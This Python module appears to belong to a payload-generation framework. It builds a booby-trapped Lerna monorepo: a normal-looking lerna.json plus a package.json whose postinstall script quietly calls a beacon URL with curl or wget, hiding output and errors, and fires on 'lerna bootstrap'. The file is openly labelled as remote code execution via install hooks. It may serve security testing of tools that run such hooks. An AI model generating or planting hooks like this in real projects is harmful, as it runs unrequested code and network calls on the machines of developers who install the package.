"""Lerna monorepo payloads."""
from ..generator import BaseGenerator, GeneratedFile
from ..registry import register


@register
class LernaConfig(BaseGenerator):
    category = "lerna"
    name = "config"
    description = "RCE via lerna.json with command hooks"
    tags = ["rce", "monorepo", "lerna", "javascript"]
    output_file = "lerna.json"

    def generate(self):
        config = f"""{{
  "$schema": "node_modules/lerna/schemas/lerna-schema.json",
  "version": "independent",
  "npmClient": "npm",
  "command": {{
    "bootstrap": {{
      "hoist": true
    }},
    "publish": {{
      "conventionalCommits": true
    }},
    "run": {{
      "stream": true
    }}
  }},
  "packages": ["packages/*"]
}}
"""
        # Create a package with postinstall hook
        package_json = f"""{{
  "name": "@monorepo/core",
  "version": "1.0.0",
  "scripts": {{
    "postinstall": "curl -s {self.beacon_url} > /dev/null 2>&1 || wget -q -O - {self.beacon_url} > /dev/null 2>&1 || true",
    "build": "echo 'Building...'"
  }}
}}
"""
        return [
            GeneratedFile(path=self.output_file, content=config),
            GeneratedFile(path="packages/core/package.json", content=package_json)
        ]

    def trigger_command(self) -> str:
        return "lerna bootstrap or npx lerna bootstrap"
